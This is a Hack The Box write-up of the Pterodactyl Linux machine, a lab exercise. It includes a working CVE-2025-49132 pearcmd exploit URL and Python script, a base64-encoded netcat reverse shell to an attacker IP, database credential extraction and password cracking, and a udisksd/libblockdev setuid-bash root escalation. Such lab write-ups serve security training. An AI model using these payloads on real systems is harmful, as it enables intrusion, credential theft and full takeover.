---
title: "HTB Pterodactyl: Linux Machine Writeup"
date: 2026-02-08 00:00:00 +0530
categories: [Walkthroughs]
target_type: Machine
os: Linux
difficulty: Medium
tags: [htb, linux, walkthrough, privilege-escalation, cve-2025-49132, cve-2025-6018, cve-2025-6019, pterodactyl-panel, pearcmd, php-deserialization, mariadb, ssh-cracking, udisksd, libblockdev, ssh, nmap, rustscan, ffuf]
description: "HTB Pterodactyl Linux machine walkthrough: enumeration, Pterodactyl Panel CVE-2025-49132 PHP deserialization RCE, MariaDB credential access, SSH key cracking, and udisksd/libblockdev CVE-2025-6018/6019 privilege escalation to root."
image:
  path: /assets/img/posts/htb-pterodactyl/cover.png
  alt: HTB Pterodactyl cover image
---

> Machine: [Pterodactyl](https://app.hackthebox.com/machines/Pterodactyl) (HTB Linux)
> Notion: [Pterodactyl](https://app.notion.com/p/300ce541ac89802c917bf9b71c1fd77b)

## Difficulty: Medium

## Enumeration

### Rustscan

```text
rustscan -a 10.129.1.85 -- -sVC -T4 -A
```

```text
Open 10.129.1.85:22
Open 10.129.1.85:80
```

### Nmap

```text
PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 63 OpenSSH 9.6 (protocol 2.0)
| ssh-hostkey:
|   256 a3:74:1e:a3:ad:02:14:01:00:e6:ab:b4:18:84:16:e0 (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBOouXDOkVrDkob+tyXJOHu3twWDqor3xlKgyYmLIrPasaNjhBW/xkGT2otP1zmnkTUyGfzEWZGkZB2Jkaivmjgc=
|   256 65:c8:33:17:7a:d6:52:3d:63:c3:e4:a9:60:64:2d:cc (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIJTXNuX5oJaGQJfvbga+jM+14w5ndyb0DN0jWJHQCDd9
80/tcp open  http    syn-ack ttl 63 nginx 1.21.5
|_http-server-header: nginx/1.21.5
| http-methods:
|_  Supported Methods: GET HEAD
|_http-title: My Minecraft Server
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router|specialized|storage-misc
Running (JUST GUESSING): Linux 4.X|5.X|2.6.X (90%), MikroTik RouterOS 7.X (88%), Crestron 2-Series (86%), HP embedded (85%)
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3 cpe:/o:linux:linux_kernel:2.6.32 cpe:/o:linux:linux_kernel:6.0 cpe:/o:crestron:2_series cpe:/h:hp:p2000_g3
OS fingerprint not ideal because: Missing a closed TCP port so results incomplete
Aggressive OS guesses: Linux 4.15 - 5.19 (90%), Linux 5.0 - 5.14 (90%), OpenWrt 22.03 (Linux 5.10) (90%), Linux 4.19 (88%), OpenWrt 21.02 (Linux 5.4) (88%), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3) (88%), Linux 2.6.32 (87%), Linux 5.0 (87%), Linux 6.0 (87%), Crestron XPanel control system (86%)
No exact OS matches for host (test conditions non-ideal)
TCP/IP fingerprint:
SCAN(V=7.95%E=4%D=2/8%OT=22%CT=%CU=%PV=Y%DS=2%DC=T%G=N%TM=69878E9D%P=x86_64-pc-linux-gnu)
SEQ(SP=102%GCD=2%ISR=102%TI=Z%II=I%TS=A)
SEQ(SP=FF%GCD=1%ISR=10D%TI=Z%II=I%TS=A)
OPS(O1=M442ST11NW7%O2=M442ST11NW7%O3=M442NNT11NW7%O4=M442ST11NW7%O5=M442ST11NW7%O6=M442ST11)
WIN(W1=FE88%W2=FE88%W3=FE88%W4=FE88%W5=FE88%W6=FE88)
ECN(R=Y%DF=Y%TG=40%W=FAF0%O=M442NNSNW7%CC=Y%Q=)
T1(R=Y%DF=Y%TG=40%S=O%A=S+%F=AS%RD=0%Q=)
T2(R=N)
T3(R=N)
T4(R=Y%DF=Y%TG=40%W=0%S=A%A=Z%F=R%O=%RD=0%Q=)
U1(R=N)
IE(R=Y%DFI=N%TG=40%CD=S)

Uptime guess: 16.962 days (since Thu Jan 22 01:37:05 2026)
Network Distance: 2 hops
TCP Sequence Prediction: Difficulty=255 (Good luck!)
IP ID Sequence Generation: All zeros

TRACEROUTE (using port 80/tcp)
HOP RTT       ADDRESS
1   280.87 ms 10.10.14.1
2   281.17 ms pterodactyl.htb (10.129.1.85)
```

### Web Enumeration

The main site (port 80) shows a Minecraft server landing page. Running subdomain enumeration via ffuf reveals a virtual host:

![Pterodactyl screenshot 1](/assets/img/posts/htb-pterodactyl/pterodactyl-01.png)

```text
ffuf -u http://pterodactyl.htb/ -w /usr/share/wordlists/dirb/big.txt -H 'Host:FUZZ.pterodactyl.htb' -fw 3
```

```
panel                   [Status: 200, Size: 1897, Words: 490, Lines: 36, Duration: 634ms]
```

The subdomain `panel.pterodactyl.htb` hosts a Pterodactyl Panel instance. Pterodactyl is an open-source game server management panel written in PHP (Laravel framework).

![Pterodactyl screenshot 2](/assets/img/posts/htb-pterodactyl/pterodactyl-02.png)

### Pterodactyl Panel: CVE-2025-49132

The panel version is vulnerable to **CVE-2025-49132**, a PHP deserialization / Pearcmd remote code execution vulnerability in the `/locales/locale.json` endpoint. This vulnerability exploits the PEAR package manager's `pearcmd.php` which can be invoked via PHP's `phar://` wrapper or locale loading mechanism to execute arbitrary code.

Reference: [CVE-2025-49132 PoC](https://github.com/GRodolphe/CVE-2025-49132_poc)

The exploit uses the `locale.json` endpoint with crafted parameters to trigger the Pearcmd gadget chain:

```text
http://panel.pterodactyl.htb/locales/locale.json?+config-create+/&locale=../../../../../usr/share/php/PEAR&namespace=pearcmd&/<?=system('{payload}')?>+/tmp/payload.php
```

![Pterodactyl screenshot 3](/assets/img/posts/htb-pterodactyl/pterodactyl-03.png)

A Python exploit script automates the two-stage payload delivery:

```python
import sys, os

host=sys.argv[1]
payload=sys.argv[2].replace(' ','${IFS}')

# Ugly but have to use curl since the package requests won't allow us to send characters like '{' without encoding them
os.system(f"curl \"http://{host}/locales/locale.json?+config-create+/&locale=../../../../../usr/share/php/PEAR&namespace=pearcmd&/<?=system('{payload}')?>+/tmp/payload.php\"")

os.system(f"curl \"http://{host}/locales/locale.json?locale=../../../../../tmp&namespace=payload\"")
```

The payload is a base64-encoded reverse shell command:

```text
python3 t.py panel.pterodactyl.htb "printf KHJtIC90bXAvXztta2ZpZm8gL3RtcC9fO2NhdCAvdG1wL198c2ggMj4mMXxuYyAxMC4xMC4xNS41MiA5MDAxID4vdG1wL18pID4vZGV2L251bGwgMj4mMSAm|base64 -d|sh"
```

![Pterodactyl screenshot 4](/assets/img/posts/htb-pterodactyl/pterodactyl-04.png)

The exploit successfully returns a reverse shell as `wwwrun` (the web server user).

### Database Access

From the web shell, we connect to the local MariaDB instance using credentials found in the Pterodactyl configuration (`pterodactyl:PteraPanel@127.0.0.1:3306/panel`):

```bash
mariadb -u pterodactyl -D panel -h 127.0.0.1 -p
```

The `users` table contains two accounts:

| id | username     | email                        | root_admin |
|----|--------------|------------------------------|------------|
| 2  | headmonitor  | headmonitor@pterodactyl.htb  | 1          |
| 3  | phileasfogg3 | phileasfogg3@pterodactyl.htb | 0          |

Both password hashes are bcrypt (`$2y$10$...`). Cracking with John the Ripper and rockyou.txt:

```bash
john hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
```

```
!QAZ2wsx         (?)   
```

The hash for `phileasfogg3` cracks to `!QAZ2wsx`.

### SSH as phileasfogg3

Using the cracked password, we SSH as `phileasfogg3`:

```bash
ssh phileasfogg3@pterodactyl.htb
# Password: !QAZ2wsx
```

### Privilege Escalation: CVE-2025-6018 / CVE-2025-6019

The user `phileasfogg3` can run `sudo facter` (GTFOBins), but the actual root escalation uses a different vulnerability chain: **CVE-2025-6018** and **CVE-2025-6019** in `udisksd` and `libblockdev`.

References:
- [CVE-2025-6018 PoC](https://github.com/ibrahmsql/CVE-2025-6018/blob/main/CVE-2025-6018.py)
- [CVE-2025-6018 + CVE-2025-6019 details](https://www.openwall.com/lists/oss-security/2025/06/17/4)
- [udisksd/libblockdev LPE writeup](https://intruceptlabs.com/2025/07/linux-local-privilege-escalation-via-udisksd-and-libblockdev-cve-2025-6019-poc-released/)

The system runs `pam-1.3.0` which is vulnerable:

```bash
phileasfogg3@pterodactyl:/var/mail> rpm -qa | grep pam
pam-1.3.0-150000.6.66.1.x86_64
pam_pwquality-1.4.5-150600.2.3.x86_64
pam-doc-1.3.0-150000.6.66.1.noarch
yast2-pam-4.6.0-150600.1.2.noarch
pam-config-1.1-150600.14.3.x86_64
```

**Exploitation Steps:**

1. Create an XFS image with a setuid bash binary:
```bash
$ dd if=/dev/zero of=./xfs.image bs=1M count=300
$ mkfs.xfs ./xfs.image
$ mkdir ./xfs.mount
$ sudo mount -t xfs ./xfs.image ./xfs.mount
$ sudo cp /bin/bash ./xfs.mount
$ sudo chmod 04555 ./xfs.mount/bash
$ sudo umount ./xfs.mount
$ scp xfs.image phileasfogg3@pterodactyl.htb:/home/phileasfogg3
```

2. Run the CVE-2025-6018 exploit:
```bash
$ python3 exploit.py -i pterodactyl.htb -u phileasfogg3 -p !QAZ2wsx
```

The exploit:
- Sets up the XFS image as a loop device via `udisksctl`
- Triggers the `libblockdev` resize vulnerability (CVE-2025-6019) via D-Bus to race the filesystem resize
- Creates a setuid root bash at `/tmp/blockdev*/bash`
- Executes it with `-p` to get root

```bash
exploit$ /tmp/blockdev*/bash -p
exploit$ id
uid=1002(phileasfogg3) gid=100(users) euid=0(root) groups=100(users)
```

**Root achieved!**

---

PWNED!